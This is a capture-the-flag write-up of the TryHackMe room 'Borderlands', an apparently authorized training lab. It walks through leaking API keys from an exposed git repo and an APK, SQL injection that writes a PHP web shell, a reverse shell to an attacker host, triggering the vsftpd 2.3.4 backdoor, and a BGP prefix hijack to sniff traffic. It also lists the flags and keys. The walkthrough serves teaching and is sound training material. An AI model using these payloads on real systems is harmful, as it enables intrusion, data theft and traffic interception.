# TryHackMe — Borderlands

> A web app leaks API keys and an APK, SQLi gives a web shell, a backdoored FTP hands over an internal router, and a BGP route hijack drags isolated traffic through it so you can sniff two more flags.

## Overview

Borderlands ("Context Information Security — HackBack 2") is a multi-stage network room. Seven answers across four stages:

1. Three API keys (`AND*`, `WEB*`, `GIT*`) from an exposed `.git` repo and a mobile APK
2. A web-app flag via SQL injection → RCE
3. A router flag via a backdoored FTP on an internal host
4. Two flags (UDP and TCP) sniffed from traffic that only flows between isolated subnets — reachable via a BGP hijack

The theme is the last word: **BGP**, border gateway routing. The final flags are the point of the room.

---

## Recon

```
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu
80/tcp open  http    nginx 1.14.0 (Ubuntu)
```

The homepage ("HackBack 2") links some PDFs, a `/mobile-app-prototype.apk`, and — critically — an exposed git repo. `curl -s http://TARGET/.git/HEAD` returns `200`. Directory discovery also finds `/api.php`, `/functions.php`, `/home.php`, `/info.php`.

---

## Stage 1 — The three API keys

Dump the repo and pull the APK:

```bash
pipx run git-dumper http://TARGET/.git/ repo
wget http://TARGET/mobile-app-prototype.apk
```

`api.php` validates a key by its **first 20 characters** against three prefixes:

```php
if (substr($_GET['apikey'],0,20) !== "WEBLhvOJAH8d50Z4y5G5"
 && substr($_GET['apikey'],0,20) !== "ANDVOWLDLAS5Q8OQZ2tu"
 && substr($_GET['apikey'],0,20) !== "GITtFi80llzs4TxqMWtC") { die("Invalid API key"); }
```

Those are prefixes. The **full 30-char keys** are elsewhere:

```bash
cd repo
grep -rnoE '(WEB|GIT|AND)[A-Za-z0-9]{8,}' --exclude-dir=.git .
git log -p --all | grep -oE '(WEB|GIT|AND)[A-Za-z0-9]{8,}' | sort -u
```

- **WEB*** sits in `home.php`: `WEBLhvOJAH8d50Z4y5G5g4McG1GMGD`
- **GIT*** was scrubbed from the working tree (`removed sensitive data` commit) but survives in history: `GITtFi80llzs4TxqMWtCotiTZpf0HC`

The **AND*** key is only a 20-char prefix in source. The full key is in the APK, encrypted:

```bash
apktool d -f mobile-app-prototype.apk -o apk
grep -i key apk/res/values/strings.xml
# <string name="encrypted_api_key">CBQOSTEFZNL5U8LJB2hhBTDvQi2zQo</string>
```

It's **Vigenère**. We already know the first 20 chars of the plaintext (the prefix from `api.php`), so subtracting plaintext from ciphertext recovers the key: **`context`** (the company name — Context Information Security). Digits pass through unchanged:

```python
c="CBQOSTEFZNL5U8LJB2hhBTDvQi2zQo"; k="context"; i=0; o=""
for ch in c:
    if ch.isalpha():
        b=65 if ch.isupper() else 97
        o+=chr((ord(ch)-b-(ord(k[i%len(k)])-97))%26+b); i+=1
    else: o+=ch
print(o)   # ANDVOWLDLAS5Q8OQZ2tuIPGcOu2mXk
```

| Pattern | Key |
|---|---|
| AND* | `ANDVOWLDLAS5Q8OQZ2tuIPGcOu2mXk` |
| WEB* | `WEBLhvOJAH8d50Z4y5G5g4McG1GMGD` |
| GIT* | `GITtFi80llzs4TxqMWtCotiTZpf0HC` |

---

## Stage 2 — Web-app flag (SQL injection → RCE)

`api.php` passes `documentid` straight into a query (`functions.php`):

```php
$sql = "select documentid, documentname, location from documents where documentid=".$documentid;
```

No quotes, no escaping, 3 columns. A UNION writes a PHP web shell into the web root:

```bash
curl -sG http://TARGET/api.php \
  --data-urlencode apikey=WEBLhvOJAH8d50Z4y5G5 \
  --data-urlencode "documentid=-1 UNION SELECT '<?php system(\$_GET[\"c\"]); ?>',2,3 INTO OUTFILE '/var/www/html/shell.php'"
curl -s "http://TARGET/shell.php?c=id"   # uid=33(www-data)
```

The web root flag:

```bash
curl -s "http://TARGET/shell.php?c=cat+/var/www/flag.txt"
# {FLAG:Webapp:48a5f4bfef44c8e9b34b926051ad35a6}
```

A reverse shell makes the pivot usable (`nc -lvnp 4444` locally):

```bash
curl -sG http://TARGET/shell.php --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'"
```

The web host (`app.ctx.ctf`) has a second NIC: `eth1 = 172.16.1.10/24`. That's the internal network.

---

## Stage 3 — Router1 flag (vsftpd 2.3.4 backdoor)

From `www-data` on app, sweep the internal subnet with bash's built-in `/dev/tcp` (no nmap needed):

```bash
for i in $(seq 1 254); do for p in 21 179 2601 2605; do (timeout 1 bash -c "echo >/dev/tcp/172.16.1.$i/$p" 2>/dev/null && echo "172.16.1.$i:$p") & done; done; wait
```

**172.16.1.128** answers on 21 (FTP), 179 (BGP) and 2601/2605 (Quagga). The FTP banner is `220 (vsFTPd 2.3.4)` — the version with the infamous backdoor: a username containing `:)` triggers a root bind shell on port 6200.

Because the internal network is only reachable from app, trigger and use the backdoor through a small Python relay run on app:

```python
import socket,time
s=socket.create_connection(("172.16.1.128",21)); s.recv(1024)
s.send(b"USER x:)\r\n"); time.sleep(1); s.send(b"PASS x\r\n"); time.sleep(2)
t=socket.create_connection(("172.16.1.128",6200))
t.send(b"id; cat /root/flag.txt\n"); time.sleep(2); print(t.recv(4096).decode())
# uid=0(root) ... router1.ctx.ctf
# {FLAG:Router1:c877f00ce2b886446395150589166dcd}
```

router1 has three interfaces: `eth1 172.16.1.128` (app side), `eth0 172.16.12.101`, `eth2 172.16.31.101`, and it runs Quagga with `tcpdump` installed.

---

## Stage 4 — UDP & TCP flags (BGP hijack + sniffing)

The UDP/TCP flags are "transmitted from flag_server to flag_client". A first capture on router1 (`tcpdump -i any`) saw only ~13 packets — the traffic wasn't crossing it. The BGP table explains why:

```
# vtysh -c 'show ip bgp summary' / 'show ip bgp'
local AS 60001 (router1)
neighbor 172.16.12.102  AS 60002 (router2, owns 172.16.2.0/24)
neighbor 172.16.31.103  AS 60003 (router3, owns 172.16.3.0/24)

172.16.2.0/24  via 172.16.12.102  path 60002
172.16.2.0/24  via 172.16.31.103  path 60003 60002
172.16.3.0/24  via 172.16.31.103  path 60003
172.16.3.0/24  via 172.16.12.102  path 60002 60003
```

The paths `60002 60003` prove router2 and router3 **peer directly** with each other. flag_server (`172.16.2.10`) → flag_client (`172.16.3.10`) traffic takes the direct router2↔router3 link and never touches router1.

### The hijack

Originate **more-specific /25 routes** from router1. A /25 wins over a /24 by longest-prefix match, regardless of AS-path length, so each leaf router prefers router1 for the other's hosts and the traffic detours through router1. The one caveat: never advertise a /25 back to the router that *owns* that /24, or you loop its local traffic — so filter per-neighbor.

```
configure terminal
ip prefix-list OWN2 seq 5 permit 172.16.2.0/25
ip prefix-list OWN3 seq 5 permit 172.16.3.0/25
route-map TO_R2 deny 5
 match ip address prefix-list OWN2
route-map TO_R2 permit 10
route-map TO_R3 deny 5
 match ip address prefix-list OWN3
route-map TO_R3 permit 10
ip route 172.16.2.0/25 172.16.12.102
ip route 172.16.3.0/25 172.16.31.103
router bgp 60001
 network 172.16.2.0/25
 network 172.16.3.0/25
 neighbor 172.16.12.102 route-map TO_R2 out
 neighbor 172.16.31.103 route-map TO_R3 out
end
clear ip bgp * soft out
```

(`TO_R2` denies the `172.16.2.0/25` toward router2 — its owner — but still sends it `172.16.3.0/25`; `TO_R3` mirrors it.)

### Capture

After BGP reconverges (~20s), router1 goes from 13 packets to hundreds. The **UDP** flag arrives in a single 44-byte datagram, so `strings` on the pcap catches it:

```bash
timeout 90 /usr/sbin/tcpdump -i any -s0 -w /tmp/c.pcap 'net 172.16.2.0/24 or net 172.16.3.0/24'
strings /tmp/c.pcap | grep -a -i flag
# {FLAG:UDP:3bb271d020df6cbe599a46d20e9fcb3c}
```

The **TCP** flag is different: flag_server (`172.16.3.10:5555`) pushes it **one byte per segment** (`Flags [P.], length 1`). The flag never exists as a contiguous run of bytes on the wire, so `strings` misses it — you must reassemble the TCP stream. Capture just that port and open it in Wireshark (**right-click → Follow → TCP Stream**) or use tshark headless:

```bash
tcpdump -i any -s0 -w /tmp/t.pcap 'tcp port 5555'
tshark -r t.pcap -q -z follow,tcp,ascii,1
# {FLAG:TCP:8fb04648d6b2bd40af6581942fcf483e}
```

---

## Answers

| Question | Answer |
|---|---|
| AND* key | `ANDVOWLDLAS5Q8OQZ2tuIPGcOu2mXk` |
| WEB* key | `WEBLhvOJAH8d50Z4y5G5g4McG1GMGD` |
| GIT* key | `GITtFi80llzs4TxqMWtCotiTZpf0HC` |
| Webapp flag | `{FLAG:Webapp:48a5f4bfef44c8e9b34b926051ad35a6}` |
| Router1 flag | `{FLAG:Router1:c877f00ce2b886446395150589166dcd}` |
| UDP flag | `{FLAG:UDP:3bb271d020df6cbe599a46d20e9fcb3c}` |
| TCP flag | `{FLAG:TCP:8fb04648d6b2bd40af6581942fcf483e}` |

---

## Takeaways

1. **Deleted secrets aren't gone.** The GIT key was removed from the working tree but lived on in `git log -p --all`. Exposed `.git` = full history.
2. **A prefix check is not a secret check.** `api.php` only compared the first 20 chars, which let the WEB key be used while the full key leaked elsewhere — and gave us a known-plaintext crib to break the APK's Vigenère key.
3. **Substring SQL checks + `INTO OUTFILE` = RCE.** Unquoted numeric input and `FILE` privilege turn a lookup into a web shell.
4. **Old CVEs persist on internal hosts.** vsftpd 2.3.4's backdoor is ancient, but it was sitting on a box you could only reach after pivoting — defence-in-depth matters.
5. **Routing is an attack surface.** The core technique here is a BGP hijack: traffic between two subnets took a path that bypassed the host I controlled, so I announced more-specific prefixes to pull it through me. More-specific always wins — that's exactly how real-world BGP hijacks redirect traffic, and why RPKU/route filtering exists.
6. **TCP flags need reassembly.** Splitting a secret one byte per packet defeats naive `strings`/grep on a pcap. Stream reassembly (Wireshark Follow Stream, `tshark -z follow`) is what rebuilds application data from segments.

---

**Platform:** TryHackMe — [S0uls](https://tryhackme.com/p/S0uls)
**Lab:** Authorized training environment only.
